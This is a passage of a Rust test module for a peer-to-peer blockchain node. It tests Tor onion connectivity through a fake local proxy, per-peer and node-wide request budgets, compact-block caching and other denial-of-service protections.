                addr,
                writer: Outbox::start(stream).unwrap(),
                rx: Arc::default(),
                outbound: false,
                snapshot_bucket: TokenBucket::new(now),
                tx_bucket: TokenBucket::for_transactions(now),
                cmpct_bucket: TokenBucket::for_compact_announcements(now),
                user_agent: String::new(),
                channels: false,
                chan_bucket: TokenBucket::for_channel_messages(now),
                reach_bucket: TokenBucket::for_reach_messages(now),
                ping_bucket: TokenBucket::for_pings(now),
                getdata_bucket: TokenBucket::for_getdata(now),
                last_useful: None,
                last_block: None,
                deep_forks: 0,
                headers_bucket: TokenBucket::for_header_requests(now),
                addr_bucket: TokenBucket::for_addresses(now),
                addr_added: 0,
                onion_added: 0,
                expected_headers: 0,
                headers_asked: None,
                headers_renewed: None,
                requested_bodies: HashMap::new(),
                bodies_to_request: VecDeque::new(),
                more_expected: false,
                headers_owed: false,
                version_received: false,
                version_sent: false,
                handshaked: false,
                ban_score: 0,
                start_height: 0,
                pending: HashMap::new(),
                consecutive_orphans: 0,
                mempool_offered: false,
                version: 0,
                remote_nonce: None,
                last_received: now,
                last_delivered: now,
                body_overdue_rounds: 0,
                last_body_delivered: Instant::now(),
                late_bodies: VecDeque::new(),
                pending_ping: None,
                requested_txs: HashMap::new(),
                announced_waiting: VecDeque::new(),
                connected_at: now,
            },
        );
        listener
    }

    /// Two nodes meet through the proxy: one connects to the other by its
    /// onion name, the proxy alone resolves it, the handshake completes, and
    /// the peer is filed under its reserved stand-in, never under the
    /// proxy's address.
    #[test]
    fn two_nodes_meet_through_the_proxy_by_onion_name() {
        let a = node();
        let listening = a.listen("127.0.0.1:0").expect("listen");
        let onion = format!("{}.onion", "x".repeat(56));
        let (proxy, asked) = crate::socks::tests::fake_proxy(vec![(onion.clone(), listening)]);
        let b = node();
        let target = crate::socks::Target::Name(onion.clone(), 21121);
        assert!(b.connect_target(&target).is_err(), "no proxy: refused");
        b.set_proxy(Some(proxy));
        b.connect_target(&target).expect("through the proxy");
        let deadline = Instant::now() + Duration::from_secs(10);
        let handshaked = |n: &Node| {
            n.shared
                .lock()
                .unwrap()
                .peers
                .values()
                .any(|p| p.handshaked)
        };
        while !(handshaked(&a) && handshaked(&b)) {
            assert!(Instant::now() < deadline, "no handshake through the proxy");
            std::thread::sleep(Duration::from_millis(50));
        }
        assert!(b.is_connected_to(target.label()));
        assert!(!b.is_connected_to(proxy));
        assert_eq!(asked.lock().unwrap()[0], format!("{onion}:21121"));
        // And an IPv4 address goes through the proxy too, never directly.
        let direct = SocketAddr::from(([10, 1, 2, 3], 21121));
        assert!(b.connect(direct).is_err());
        assert!(asked.lock().unwrap().iter().any(|x| x == "10.1.2.3:21121"));
    }

    fn test_onion() -> crate::wire::OnionAddr {
        crate::wire::OnionAddr {
            name: format!("{}d", "k".repeat(55)),
            port: 21121,
            last_seen: 0,
        }
    }

    /// Reads every frame the node wrote to `other` within 300 ms.
    fn frames_from(other: &mut TcpStream, net: Network) -> Vec<Message> {
        other
            .set_read_timeout(Some(Duration::from_millis(300)))
            .expect("timeout");
        let mut buf = Vec::new();
        let mut chunk = [0u8; 4096];
        while let Ok(k) = other.read(&mut chunk) {
            if k == 0 {
                break;
            }
            buf.extend_from_slice(&chunk[..k]);
        }
        let mut out = Vec::new();
        let mut at = 0;
        while at < buf.len() {
            match Message::parse(&buf[at..], magic_for(net)) {
                Ok((m, used)) => {
                    out.push(m);
                    at += used;
                }
                Err(_) => break,
            }
        }
        out
    }

    /// A node announces its onion service to a protocol-4 peer at the
    /// handshake, and never to a protocol-3 one, which would take the
    /// unknown command for a malformed frame.
    #[test]
    fn the_onion_service_is_announced_to_modern_peers_only() {
        for (version, expected) in [(3u32, false), (4u32, true)] {
            let n = node();
            n.set_own_onion(Some(test_onion()));
            let listener = anonymous_peer(&n, 7);
            assert!(n.handle(
                7,
                Message::Version {
                    version,
                    timestamp: unix_now(),
                    nonce: 0x0123_4567,
                    user_agent: "peer".into(),
                    start_height: 0,
                }
            ));
            assert!(n.handle(7, Message::VerAck));
            let (mut other, _) = listener.accept().expect("accept");
            let got = frames_from(&mut other, NETWORK)
                .into_iter()
                .any(|m| matches!(&m, Message::OnionAddr(v) if v[0].name == test_onion().name));
            assert_eq!(got, expected, "protocol {version}");
        }
    }

    /// An `onionaddr` from an established peer fills the onion book; from a
    /// stranger, it is not read.
    #[test]
    fn onion_names_are_learned_from_established_peers_only() {
        let n = node();
        let _l = anonymous_peer(&n, 7);
        assert!(n.handle(7, Message::OnionAddr(vec![test_onion()])));
        assert_eq!(n.onion_count(), 0, "before the handshake: ignored");
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).expect("peer");
            p.version_received = true;
            p.handshaked = true;
            p.version = 4;
        }
        assert!(n.handle(7, Message::OnionAddr(vec![test_onion()])));
        assert_eq!(n.onion_count(), 1);
        assert_eq!(n.onions_to_try(5).len(), 1);
        n.set_own_onion(Some(test_onion()));
        assert!(n.onions_to_try(5).is_empty(), "never this node's own");
    }

    /// The check of this node's own onion service: nothing to check without
    /// a proxy or an onion name; through a proxy, an answer of the service
    /// is a success, a refusal (the service is offline) a failure — the
    /// call a contact would make, made by the node itself.
    #[test]
    fn the_own_onion_check_calls_it_through_the_proxy() {
        use std::io::{Read, Write};
        let n = node();
        assert!(n.probe_own_onion().is_none(), "no onion, no proxy");
        n.set_own_onion(Some(test_onion()));
        assert!(n.probe_own_onion().is_none(), "no proxy");
        // A SOCKS5 proxy answering `reply` to the connect request.
        let proxy = |reply: u8| {
            let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
            let addr = l.local_addr().unwrap();
            std::thread::spawn(move || {
                let (mut c, _) = l.accept().unwrap();
                let mut b = [0u8; 512];
                let _ = c.read(&mut b);
                c.write_all(&[5, 0]).unwrap();
                let _ = c.read(&mut b);
                c.write_all(&[5, reply, 0, 1, 0, 0, 0, 0, 0, 0]).unwrap();
                std::thread::sleep(std::time::Duration::from_millis(200));
            });
            addr
        };
        n.set_proxy(Some(proxy(0)));
        assert!(matches!(n.probe_own_onion(), Some(Ok(()))));
        n.set_proxy(Some(proxy(4)));
        assert!(matches!(n.probe_own_onion(), Some(Err(_))));
    }

    /// What the onion check learns is reported with the onion status, and
    /// a node that never checked reads as starting.
    #[test]
    fn the_own_onion_check_is_reported() {
        let n = node();
        assert_eq!(n.onion_status().check, OnionCheck::Starting);
        for c in [
            OnionCheck::Answers,
            OnionCheck::Silent,
            OnionCheck::Starting,
        ] {
            n.set_own_onion_check(c);
            assert_eq!(n.onion_status().check, c);
            assert_eq!(OnionCheck::from_code(c.code()), c);
        }
        assert_eq!(OnionCheck::Starting.word(), "starting");
        assert_eq!(OnionCheck::Answers.word(), "reachable");
        assert_eq!(OnionCheck::Silent.word(), "unreachable");
    }

    /// Through Tor, the second outbound link to the same node (same nonce) is
    /// dropped; without Tor, or for inbound links, nothing changes.
    #[test]
    fn the_same_node_reached_twice_through_tor_counts_once() {
        for tor in [true, false] {
            let n = node();
            if tor {
                n.set_proxy(Some(SocketAddr::from(([127, 0, 0, 1], 9))));
            }
            let _a = anonymous_peer(&n, 7);
            let _b = anonymous_peer(&n, 8);
            let first = {
                let mut g = n.shared.lock().unwrap();
                for p in g.peers.values_mut() {
                    p.outbound = true;
                }
                g.peers[&7].addr
            };
            let version = |nonce| Message::Version {
                version: PROTOCOL_VERSION,
                timestamp: unix_now(),
                nonce,
                user_agent: "peer".into(),
                start_height: 0,
            };
            // A gossip-learned link that came first never makes the
            // configured one redundant: here, 7 is not configured yet.
            assert!(n.handle(7, version(0x5151)), "the first link is kept");
            let alias = n.shared.lock().unwrap().peers[&8].addr;
            if tor {
                let _c = anonymous_peer(&n, 9);
                n.shared.lock().unwrap().peers.get_mut(&9).unwrap().outbound = true;
                assert!(
                    n.handle(9, version(0x5151)),
                    "the first link is no configured target: nothing is dropped"
                );
                n.shared.lock().unwrap().peers.remove(&9);
            }
            n.set_configured_targets(vec![first]);
            let second = n.handle(8, version(0x5151));
            if tor {
                assert!(!second, "the newer link to the same node is dropped");
                n.shared.lock().unwrap().peers.remove(&8);
                assert!(
                    n.is_connected_to(alias),
                    "its address is not dialed again while the first link lasts"
                );
            } else {
                assert!(second, "without Tor, nothing is compared");
            }
        }
    }

    /// Through Tor, an entry point reached by its clear address and then by
    /// its configured onion name keeps the onion link, the authenticated
    /// one, and the clear address is not dialed again while it lasts; the
    /// other way round, the newer clear link is dropped (round 6, `compl`).
    #[test]
    fn a_configured_onion_link_replaces_the_clear_one_to_the_same_node() {
        for onion_first in [false, true] {
            let n = node();
            n.set_proxy(Some(SocketAddr::from(([127, 0, 0, 1], 9))));
            let onion = test_onion();
            let label = crate::socks::Target::Name(onion.host(), onion.port).label();
            let clear = SocketAddr::from(([203, 0, 113, 7], 8333));
            n.shared
                .lock()
                .unwrap()
                .onions
                .add(onion.clone(), unix_now());
            n.set_configured_targets(vec![clear, label]);
            let _a = anonymous_peer(&n, 7);
            let _b = anonymous_peer(&n, 8);
            let (first, second) = if onion_first {
                (label, clear)
            } else {
                (clear, label)
            };
            {
                let mut g = n.shared.lock().unwrap();
                for (id, a) in [(7, first), (8, second)] {
                    let p = g.peers.get_mut(&id).unwrap();
                    p.outbound = true;
                    p.addr = a;
                }
            }
            let version = Message::Version {
                version: PROTOCOL_VERSION,
                timestamp: unix_now(),
                nonce: 0x5151,
                user_agent: "peer".into(),
                start_height: 0,
            };
            assert!(n.handle(7, version.clone()));
            let kept = n.handle(8, version);
            let left: Vec<SocketAddr> = n
                .shared
                .lock()
                .unwrap()
                .peers
                .values()
                .map(|p| p.addr)
                .collect();
            if onion_first {
                assert!(!kept, "the newer clear link is dropped");
                n.shared.lock().unwrap().peers.remove(&8);
            } else {
                assert!(kept, "the onion link is kept");
                assert_eq!(left, vec![label], "and the clear one is closed");
            }
            assert!(n.is_linked_to_entry(label));
            assert!(
                n.is_linked_to_entry(clear),
                "the clear address is not dialed again while the onion link lasts"
            );
            // Nor from the address book, where its handshake proved it.
            n.seed_addresses(&[crate::wire::NetAddr {
                ip: [203, 0, 113, 7],
                port: 8333,
                last_seen: unix_now(),
            }]);
            assert_eq!(n.address_count(), 1, "the book holds it");
            assert!(
                n.addresses_to_try(8)
                    .iter()
                    .all(|a| a.ip != [203, 0, 113, 7]),
                "onion_first={onion_first}"
            );
        }
    }

    /// The Tor counts: an outbound peer filed under an onion name's stand-in
    /// is a connection to an onion service; an inbound loopback peer is one
    /// handed over by Tor, but only when this node serves an onion.
    #[test]
    fn the_onion_status_counts_what_tor_brings() {
        let n = node();
        let _a = anonymous_peer(&n, 7);
        let _b = anonymous_peer(&n, 8);
        let onion = test_onion();
        let label = crate::socks::Target::Name(onion.host(), onion.port).label();
        {
            let mut g = n.shared.lock().unwrap();
            for p in g.peers.values_mut() {
                p.version_received = true;
                p.handshaked = true;
            }
            let p = g.peers.get_mut(&7).expect("peer");
            p.outbound = true;
            p.addr = label;
            g.onions.add(onion.clone(), unix_now());
        }
        let s = n.onion_status();
        assert_eq!(
            (s.serving, s.known, s.outbound, s.inbound),
            (false, 1, 1, 0)
        );
        n.set_own_onion(Some(crate::wire::OnionAddr {
            name: "b".repeat(55) + "d",
            ..onion
        }));
        let s = n.onion_status();
        assert_eq!((s.serving, s.outbound, s.inbound), (true, 1, 1));
        n.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&8)
            .unwrap()
            .handshaked = false;
        assert_eq!(n.onion_status().inbound, 0, "established peers only");
    }

    /// Reads every frame the node sent to a peer plugged in with
    /// `anonymous_peer`, until the socket stays quiet.
    fn frames_sent(listener: &TcpListener, net: Network) -> Vec<Message> {
        let (mut other, _) = listener.accept().expect("accept");
        other
            .set_read_timeout(Some(Duration::from_millis(300)))
            .expect("timeout");
        let mut buf = Vec::new();
        let mut chunk = [0u8; 4096];
        while let Ok(k) = other.read(&mut chunk) {
            if k == 0 {
                break;
            }
            buf.extend_from_slice(&chunk[..k]);
        }
        let mut out = Vec::new();
        let mut at = 0;
        while at < buf.len() {
            match Message::parse(&buf[at..], magic_for(net)) {
                Ok((m, used)) => {
                    out.push(m);
                    at += used;
                }
                Err(_) => break,
            }
        }
        out
    }

    /// While a node catches up, a block forking below its finality depth is
    /// taken from a peer it dialed, not from one that dialed it; once bound,
    /// from nobody — and in no case does it cost the sender anything.
    #[test]
    fn deep_forks_while_catching_up_come_from_peers_we_dialed() {
        use crate::sig::SchemeId;
        let n = node();
        n.with_chain(|c| c.set_finality_hold(Some(crate::chain::FINALITY_HOLD_SECS)));
        let at = |h: u64| crate::chain::GENESIS_TIME + h * crate::consensus::TARGET_BLOCK_SECS;
        let mut own = Chain::new(NETWORK, genesis_block(NETWORK));
        for h in 1..=crate::consensus::MAX_REORG_DEPTH + 5 {
            let b = own
                .mine_block(
                    Hash256([2u8; 32]),
                    SchemeId::LamportOts,
                    &[],
                    at(h),
                    50_000_000,
                )
                .expect("mining");
            own.connect(&b, at(h) + 1).expect("connect");
            n.with_chain(|c| c.connect(&b, at(h) + 1)).expect("connect");
        }
        let other = Chain::new(NETWORK, genesis_block(NETWORK));
        let sibling = |miner: u8| {
            other
                .mine_block(
                    Hash256([miner; 32]),
                    SchemeId::LamportOts,
                    &[],
                    at(1),
                    50_000_000,
                )
                .expect("mining a sibling of block 1")
        };
        let (s1, s2, s3) = (sibling(7), sibling(8), sibling(9));
        let known = |b: &Block| n.with_chain(|c| c.has_block(&b.header.block_id()));
        let score = |id: u64| n.shared.lock().unwrap().peers[&id].ban_score;
        let shake = |id: u64, outbound: bool| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
            p.outbound = outbound;
        };
        let _in = anonymous_peer(&n, 1);
        shake(1, false);
        let _out = anonymous_peer(&n, 2);
        shake(2, true);
        assert!(!n.with_chain(|c| c.finality_binds()), "catching up");

        assert!(n.handle(1, Message::Block(Box::new(s1.clone()))));
        assert!(!known(&s1), "not from a peer that dialed us");
        assert_eq!(n.stats.deep_forks_ignored.load(Ordering::Relaxed), 1);
        assert!(n.handle(2, Message::Block(Box::new(s2.clone()))));
        assert!(known(&s2), "from a peer we dialed");

        n.with_chain(|c| c.bind_finality());
        assert!(n.handle(2, Message::Block(Box::new(s3.clone()))));
        assert!(!known(&s3), "once bound, from nobody");
        assert_eq!(
            (score(1), score(2)),
            (0, 0),
            "and never at the sender's cost"
        );
    }

    /// A peer's `getdata` budget spans its requests: once spent, its next
    /// request waits until the budget refills, then is served. Slowed down,
    /// never left without an answer.
    #[test]
    fn getdata_waits_for_the_budget_across_requests() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let genesis = n.with_chain(|c| c.tip_id());
        let ask = Message::GetData(vec![InvItem {
            kind: InvKind::Block,
            hash: genesis,
        }]);
        let shake = |id: u64| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        };
        let blocks_to = |l: &TcpListener| {
            frames_sent(l, net)
                .into_iter()
                .filter(|m| matches!(m, Message::Block(_)))
                .count()
        };
        let served = anonymous_peer(&n, 7);
        shake(7);
        let t0 = Instant::now();
        assert!(n.handle(7, ask.clone()));
        assert!(t0.elapsed() < Duration::from_millis(200), "no wait");
        assert_eq!(blocks_to(&served), 1, "within its budget, a peer is served");

        // A budget spent, and a quarter of a second owed.
        let spent = anonymous_peer(&n, 8);
        shake(8);
        n.shared
            .lock()
            .unwrap()
            .peers
            .get_mut(&8)
            .unwrap()
            .getdata_bucket
            .spend(
                GETDATA_BUCKET_MAX + GETDATA_RATE_PER_SEC / 4,
                Instant::now(),
                GETDATA_BUCKET_MAX,
                GETDATA_RATE_PER_SEC,
            );
        let t0 = Instant::now();
        assert!(n.handle(8, ask), "a spent budget is no misconduct");
        assert!(
            t0.elapsed() >= Duration::from_millis(240),
            "the request waited for the debt: {:?}",
            t0.elapsed()
        );
        assert_eq!(blocks_to(&spent), 1, "then it is served");
    }

    /// The node-wide budget is waited for before a request of whole blocks,
    /// never decided on while serving it: a request that waited is served
    /// whole, what it costs beyond is owed. A compact block, what a new tip
    /// travels as, never waits for it (rounds 5 and 6, `arch`).
    #[test]
    fn the_node_wide_budget_slows_whole_blocks_and_drops_nothing() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let genesis = n.with_chain(|c| c.tip_id());
        let shake = |id: u64| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        };
        let owe = |secs_quarter: u64| {
            n.shared.lock().unwrap().getdata_global.spend(
                GETDATA_GLOBAL_MAX + secs_quarter * GETDATA_GLOBAL_RATE_PER_SEC / 4,
                Instant::now(),
                GETDATA_GLOBAL_MAX,
                GETDATA_GLOBAL_RATE_PER_SEC,
            )
        };
        // A compact block does not wait for what other peers spent.
        let tip = anonymous_peer(&n, 9);
        shake(9);
        owe(4);
        let t0 = Instant::now();
        assert!(n.handle(
            9,
            Message::GetData(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: genesis,
            }])
        ));
        assert!(
            t0.elapsed() < Duration::from_millis(200),
            "{:?}",
            t0.elapsed()
        );
        assert_eq!(
            frames_sent(&tip, net)
                .into_iter()
                .filter(|m| matches!(m, Message::CmpctBlock(_)))
                .count(),
            1
        );

        // A whole block waits for the node-wide debt, then is served.
        let bulk = anonymous_peer(&n, 10);
        shake(10);
        n.shared.lock().unwrap().getdata_global = TokenBucket {
            tokens: GETDATA_GLOBAL_MAX,
            last: Instant::now(),
        };
        owe(1);
        let t0 = Instant::now();
        assert!(n.handle(
            10,
            Message::GetData(vec![InvItem {
                kind: InvKind::Block,
                hash: genesis,
            }])
        ));
        assert!(
            t0.elapsed() >= Duration::from_millis(240),
            "it waited: {:?}",
            t0.elapsed()
        );
        assert_eq!(
            frames_sent(&bulk, net)
                .into_iter()
                .filter(|m| matches!(m, Message::Block(_)))
                .count(),
            1,
            "and nothing was dropped"
        );
    }

    /// A burst of peers asking for the same new tip share one built compact
    /// block: it is built once, kept, and reused — not recomputed under the
    /// lock for each of them (campaign 11, `cart`).
    #[test]
    fn a_compact_block_is_built_once_and_reused_for_a_burst() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let genesis = n.with_chain(|c| c.tip_id());
        let shake = |id: u64| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        };
        let ask = Message::GetData(vec![InvItem {
            kind: InvKind::CompactBlock,
            hash: genesis,
        }]);
        let compact_to = |l: &TcpListener| {
            frames_sent(l, net)
                .into_iter()
                .find_map(|m| match m {
                    Message::CmpctBlock(c) => Some(*c),
                    _ => None,
                })
                .expect("a compact block")
        };

        let a = anonymous_peer(&n, 7);
        shake(7);
        assert!(n.handle(7, ask.clone()));
        let first = compact_to(&a);
        // Hold a strong reference so the first build's allocation is not
        // freed and handed back to a later one — the pointer check would
        // otherwise be fooled by the allocator reusing the address.
        let entry_for = |g: &Shared, id: Hash256| -> std::sync::Arc<CompactBlock> {
            g.compact_cache
                .iter()
                .find(|cc| cc.id == id)
                .expect("cached after the serve")
                .block
                .clone()
        };
        let keep1 = {
            let g = n.shared.lock().unwrap();
            entry_for(&g, genesis)
        };
        let ptr1 = std::sync::Arc::as_ptr(&keep1);

        // A second peer, within the cache's life: the very same build is
        // reused — the kept Arc is unchanged — and the bytes match.
        let b = anonymous_peer(&n, 8);
        shake(8);
        assert!(n.handle(8, ask.clone()));
        let second = compact_to(&b);
        let ptr2 = {
            let g = n.shared.lock().unwrap();
            std::sync::Arc::as_ptr(&entry_for(&g, genesis))
        };
        assert_eq!(ptr1, ptr2, "the compact block was reused, not rebuilt");
        assert_eq!(first.nonce, second.nonce, "same sender nonce");
        assert_eq!(first.encode(), second.encode(), "byte-identical");

        // Once the entry is stale, the next serve rebuilds it (a new Arc),
        // so the sender nonce still rotates.
        {
            let mut g = n.shared.lock().unwrap();
            for cc in g.compact_cache.iter_mut() {
                cc.built = cc
                    .built
                    .checked_sub(COMPACT_CACHE_TTL + Duration::from_secs(1))
                    .unwrap_or(cc.built);
            }
        }
        assert!(n.handle(7, ask));
        let ptr3 = {
            let g = n.shared.lock().unwrap();
            std::sync::Arc::as_ptr(&entry_for(&g, genesis))
        };
        assert_ne!(ptr1, ptr3, "a stale entry is rebuilt");
        drop(keep1);
    }

    /// A peer rotating its compact requests cannot keep the node rebuilding
    /// compacts under the lock for free. Within the recent window the cache
    /// holds one entry per block, so rotation reuses after the first build of
    /// each. A compact request for an OLD block is still served as a compact
    /// block, but its whole-block cost is charged to the node-wide budget, so
    /// rotating old ids is throttled by that budget however many peers do it
    /// (campaign 11, round 2, `cart`).
    #[test]
    fn rotating_compact_requests_are_bounded_and_old_ids_pay_the_node_wide_budget() {
        use crate::sig::SchemeId;
        let net = Network::Testnet;
        let n = node();
        let at = |h: u64| crate::chain::GENESIS_TIME + h * crate::consensus::TARGET_BLOCK_SECS;
        // Mine well past the window so height 1 is old.
        let depth = COMPACT_SERVE_WINDOW + 3;
        for h in 1..=depth {
            let b = n
                .with_chain(|c| {
                    c.mine_block(
                        Hash256([2u8; 32]),
                        SchemeId::LamportOts,
                        &[],
                        at(h),
                        50_000_000,
                    )
                })
                .expect("mine");
            n.with_chain(|c| c.connect(&b, at(h) + 1)).expect("connect");
        }
        let tip = n.with_chain(|c| c.tip_id());
        let prev = n.with_chain(|c| c.active_at(depth - 1)).expect("tip-1");
        let old = n.with_chain(|c| c.active_at(1)).expect("block 1");

        let shake = |id: u64| {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&id).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        };
        let ask = |h: Hash256| {
            Message::GetData(vec![InvItem {
                kind: InvKind::CompactBlock,
                hash: h,
            }])
        };

        let a = anonymous_peer(&n, 7);
        shake(7);

        // Alternate the two recent ids across six requests. Keep every built
        // Arc alive so a reused allocation cannot be mistaken for a rebuild.
        let mut kept: Vec<std::sync::Arc<CompactBlock>> = Vec::new();
        let mut distinct: std::collections::HashSet<*const CompactBlock> = Default::default();
        for round in 0..6u64 {
            let h = if round % 2 == 0 { tip } else { prev };
            assert!(n.handle(7, ask(h)));
            let g = n.shared.lock().unwrap();
            let cc = g
                .compact_cache
                .iter()
                .find(|cc| cc.id == h)
                .expect("cached after serve");
            distinct.insert(std::sync::Arc::as_ptr(&cc.block));
            kept.push(cc.block.clone());
        }
        // Two recent ids ⇒ at most two builds, however many requests: the
        // rotation is bounded, not one build per request.
        assert!(
            distinct.len() <= 2,
            "rotation rebuilt too often: {} builds",
            distinct.len()
        );
        let _ = frames_sent(&a, net);
        drop(kept);

        // A recent-tip compact does NOT touch the node-wide budget; an OLD
        // block asked for as compact is still served as a compact block, but
        // it spends the node-wide budget (its whole-block size), which is
        // what throttles a rotating-old-id flood across peers. The raw token
        // count is read (not `level`), because the budget's refill rate would
        // instantly replenish a tiny regtest block and mask the spend.
        let raw = |n: &Node| n.shared.lock().unwrap().getdata_global.tokens;
        let b = anonymous_peer(&n, 8);
        shake(8);
        assert_eq!(raw(&n), GETDATA_GLOBAL_MAX, "untouched so far");
        assert!(n.handle(8, ask(tip)));
        assert_eq!(
            raw(&n),
            GETDATA_GLOBAL_MAX,
            "a recent tip is exempt from the node-wide budget"
        );
        assert!(n.handle(8, ask(old)));
        let frames = frames_sent(&b, net);
        assert!(
            frames.iter().any(|m| matches!(m, Message::CmpctBlock(_))),
            "an old compact request is still served a compact block"
        );
        assert!(
            raw(&n) < GETDATA_GLOBAL_MAX,
            "an old compact request spends the node-wide budget"
        );
    }

    #[test]
    fn a_bucket_says_when_it_holds_something_again() {
        let (max, rate) = (GETDATA_BUCKET_MAX, GETDATA_RATE_PER_SEC);
        let t0 = Instant::now();
        let mut b = TokenBucket::for_getdata(t0);
        assert_eq!(b.ready_in(t0, max, rate, 1), Duration::ZERO);
        b.spend(max + rate, t0, max, rate);
        let w = b.ready_in(t0, max, rate, 1);
        assert!(
            w > Duration::from_millis(990) && w < Duration::from_millis(1_010),
            "{w:?}"
        );
        let later = t0 + Duration::from_secs(2);
        assert_eq!(b.ready_in(later, max, rate, 1), Duration::ZERO);
        // Waiting for half the burst: the debt, then four seconds of refill.
        let w = b.ready_in(t0, max, rate, max / 2);
        assert!(
            w > Duration::from_millis(4_990) && w < Duration::from_millis(5_010),
            "{w:?}"
        );
    }

    /// What the level cannot cover is owed: the budget refills only once the
    /// debt is paid, at the sustained rate.
    #[test]
    fn a_getdata_budget_carries_its_debt() {
        let (max, rate) = (GETDATA_BUCKET_MAX, GETDATA_RATE_PER_SEC);
        let t0 = Instant::now();
        let mut b = TokenBucket::for_getdata(t0);
        // The burst, then two seconds' worth more.
        b.spend(max + 2 * rate, t0, max, rate);
        assert_eq!(b.level(t0, max, rate), 0);
        assert_eq!(b.level(t0 + Duration::from_millis(1_999), max, rate), 0);
        assert_eq!(b.level(t0 + Duration::from_secs(3), max, rate), rate);
        // Without debt, the level is simply lowered.
        let mut c = TokenBucket::for_getdata(t0);
        c.spend(rate, t0, max, rate);
        assert_eq!(c.level(t0, max, rate), max - rate);
    }

    /// A ping is answered only after the handshake, and only within the
    /// peer's budget: a stream of pings no longer queues a stream of pongs
    /// that bypass the outbox cap.
    #[test]
    fn pings_are_answered_within_a_budget_after_the_handshake() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let early = anonymous_peer(&n, 6);
        assert!(n.handle(6, Message::Ping(1)));
        let pongs = frames_sent(&early, net)
            .into_iter()
            .filter(|m| matches!(m, Message::Pong(_)))
            .count();
        assert_eq!(pongs, 0, "no pong before the handshake");

        let listener = anonymous_peer(&n, 7);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).expect("peer");
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        }
        for k in 0..200u64 {
            assert!(n.handle(7, Message::Ping(k)), "a ping is never misbehavior");
        }
        let pongs = frames_sent(&listener, net)
            .into_iter()
            .filter(|m| matches!(m, Message::Pong(_)))
            .count();
        assert!(pongs >= PING_BUCKET_MAX as usize, "the burst is answered");
        assert!(
            pongs <= PING_BUCKET_MAX as usize + 2,
            "the rest is not: {pongs} pongs for 200 pings"
        );
    }

    /// An outbound peer on a private or loopback address is never handed out
    /// in a reply to `getaddr` on a public network.
    #[test]
    fn a_private_peer_address_is_not_handed_out() {
        let net = Network::Testnet;
        let n = Node::new(net, Chain::new(net, genesis_block(net)));
        let listener = anonymous_peer(&n, 7);
        {
            let mut g = n.shared.lock().unwrap();
            let p = g.peers.get_mut(&7).expect("peer");
            p.outbound = true;
            p.version_received = true;
            p.version_sent = true;
            p.handshaked = true;
        }
        assert!(n.handle(7, Message::GetAddr));
        let (mut other, _) = listener.accept().expect("accept");
        other
            .set_read_timeout(Some(Duration::from_millis(300)))
            .expect("timeout");
        let mut buf = Vec::new();
        let mut chunk = [0u8; 4096];
        while let Ok(k) = other.read(&mut chunk) {
            if k == 0 {
                break;
            }
            buf.extend_from_slice(&chunk[..k]);
        }
        let mut handed_out = Vec::new();
        let mut at = 0;
        while at < buf.len() {
            match Message::parse(&buf[at..], magic_for(net)) {
                Ok((m, used)) => {
                    if let Message::Addr(v) = m {
                        handed_out.extend(v);
                    }
                    at += used;
                }
                Err(_) => break,
            }
        }
        assert!(
            handed_out.iter().all(|a| a.ip[0] != 127),
            "a loopback peer was handed out: {handed_out:?}"
        );
    }

    /// The requests a peer's synchronization sends for `bodies` when it
    /// announced `ahead` blocks more than we have.
    fn body_requests(ahead: u64, bodies: usize) -> Vec<Outgoing> {
        let n = node();
        let _l = anonymous_peer(&n, 7);
        let mut g = n.shared.lock().unwrap();
        let Shared {
            ref chain,
            ref mut peers,
            ..
        } = *g;
        let p = peers.get_mut(&7).expect("peer");
        p.handshaked = true;
        p.start_height = chain.height() + ahead;
        p.bodies_to_request
            .extend((0..bodies as u8).map(|i| Hash256([i.wrapping_add(1); 32])));
        let mut out = Vec::new();
        p.continue_sync(7, chain, &mut out, Instant::now(), false);
        out
    }

    /// Catching up, the bodies are asked for whole, one request each; near
    /// the tip, as compact blocks in one request. A compact block of the past
    /// cost a second round trip per block: one block every 2.5 s through a
    /// 300 ms link, against sixteen per round trip whole.
    #[test]
    fn a_catch_up_asks_for_whole_blocks_one_per_request() {
        let far = body_requests(1_000, 5);
        assert_eq!(far.len(), 5);
        for o in &far {
            match &o.message {
                Message::GetData(items) => {
                    assert_eq!(items.len(), 1);
                    assert_eq!(items[0].kind, InvKind::Block);
                }
                m => panic!("unexpected {m:?}"),
            }
        }
        let near = body_requests(3, 5);
        assert_eq!(near.len(), 1);
        match &near[0].message {
            Message::GetData(items) => {
                assert_eq!(items.len(), 5);
                assert!(items.iter().all(|i| i.kind == InvKind::CompactBlock));
            }
            m => panic!("unexpected {m:?}"),
        }
    }

    /// A thousand addresses from all-distinct /16 groups, starting at `start`.
    fn group_batch(start: u32) -> Vec<NetAddr> {
        (0..crate::wire::MAX_ADDR as u32)
            .map(|i| {
                let g = start + i;
                NetAddr {
                    ip: [11 + (g >> 8) as u8 % 100, g as u8, 1, 1],
                    port: 21021,
                    last_seen: 1,
                }
            })
            .collect()
    }

    /// An `Addr` pushed before the handshake is not read.
    ///
    /// With the address book full, each address from a new group makes us scan
    /// the five hundred twelve groups to evict one: nearly eight milliseconds of
    /// global lock for sixteen kibibytes received, with neither bucket nor
    /// introduction. A single anonymous connection thus held the lock almost
